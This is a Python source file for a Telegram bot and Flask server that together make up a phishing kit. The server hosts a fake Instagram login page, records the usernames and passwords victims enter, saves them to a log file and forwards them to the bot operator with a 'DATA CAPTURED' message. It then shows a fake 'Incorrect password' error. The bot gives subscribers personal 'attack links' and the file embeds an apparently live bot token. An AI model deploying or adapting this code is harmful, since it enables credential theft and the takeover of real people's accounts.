import telebot
from flask import Flask, request, render_template_string
import threading
import os
import requests
import json

# --- [ UPDATED CONFIG ] ---
API_TOKEN = '8666034301:AAHksgPWYvDYtNLXqsuQpq6ycVErcqnQBAA'
CH_ID = "@ZXINOXHAX"
# ⚠️ Render se link milne ke baad yahan "https://..." wala link daal dena
HOST_URL = "https://TEMP-LINK.com" 

bot = telebot.TeleBot(API_TOKEN)
app = Flask(__name__)
LOG_FILE = "logs.json"

if not os.path.exists(LOG_FILE):
    with open(LOG_FILE, "w") as f: json.dump([], f)

# --- [ WEB UI - PURPLE NEON STYLE ] ---
HTML_TEMPLATE = '''
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram • Login</title>
    <style>
        body { background: #000; color: #fff; font-family: -apple-system, sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .box { background: #0a0a0a; border: 1px solid #7b2cbf; padding: 40px; width: 320px; border-radius: 12px; box-shadow: 0 0 30px rgba(123, 44, 191, 0.4); text-align: center; }
        .logo { font-size: 38px; font-weight: bold; margin-bottom: 5px; background: linear-gradient(to right, #7b2cbf, #9d4edd); -webkit-background-clip: text; -webkit-text-fill-color: transparent; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #222; background: #111; color: #fff; border-radius: 4px; box-sizing: border-box; outline: none; }
        button { width: 100%; padding: 12px; background: #7b2cbf; border: none; color: #fff; font-weight: bold; border-radius: 4px; margin-top: 15px; cursor: pointer; transition: 0.3s; }
        button:hover { background: #9d4edd; }
    </style>
</head>
<body>
    <div class="box">
        <div class="logo">Instagram</div>
        <p style="color:#ed4956; font-size:13px; display:{{ 'block' if error else 'none' }}">Incorrect password. Please try again.</p>
        <form method="post">
            <input type="text" name="u" placeholder="Username, email, or phone" required>
            <input type="password" name="p" placeholder="Password" required>
            <button type="submit">Log In</button>
        </form>
    </div>
</body>
</html>
'''

# --- [ FUNCTIONS ] ---
def is_subscribed(chat_id):
    try:
        status = bot.get_chat_member(CH_ID, chat_id).status
        return status in ['member', 'administrator', 'creator']
    except: return False

@app.route('/<uid>', methods=['GET', 'POST'])
def index(uid):
    error = False
    if request.method == 'POST':
        u, p = request.form.get('u'), request.form.get('p')
        with open(LOG_FILE, "r+") as f:
            data = json.load(f); data.append({"user": u, "pass": p}); f.seek(0); json.dump(data, f)
        bot.send_message(uid, f"🚨 <b>DATA CAPTURED!</b>\n\n👤 User: <code>{u}</code>\n🔑 Pass: <code>{p}</code>", parse_mode='HTML')
        error = True
    return render_template_string(HTML_TEMPLATE, error=error)

# --- [ BOT HANDLERS ] ---
@bot.message_handler(commands=['start'])
def start(message):
    uid = message.chat.id
    if not is_subscribed(uid):
        markup = telebot.types.InlineKeyboardMarkup()
        markup.add(telebot.types.InlineKeyboardButton("📢 JOIN CHANNEL", url=f"https://t.me/{CH_ID.replace('@','')}"))
        bot.send_message(uid, f"💜 <b>ACCESS DENIED!</b>\n\nPlease join {CH_ID} to use this bot.", reply_markup=markup)
        return
    
    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(telebot.types.InlineKeyboardButton("🚀 DEPLOY LINK", callback_data="gen"))
    bot.send_message(uid, "✅ <b>ZXINOX SYSTEM ONLINE</b>\n\nClick below to get your attack link.", reply_markup=markup, parse_mode='HTML')

@bot.callback_query_handler(func=lambda call: call.data == "gen")
def gen(call):
    bot.send_message(call.message.chat.id, f"🔗 <b>YOUR ATTACK LINK:</b>\n\n<code>{HOST_URL}/{call.message.chat.id}</code>", parse_mode='HTML')

if __name__ == "__main__":
    # Render uses port 10000 by default
    threading.Thread(target=lambda: app.run(host='0.0.0.0', port=10000), daemon=True).start()
    bot.infinity_polling()
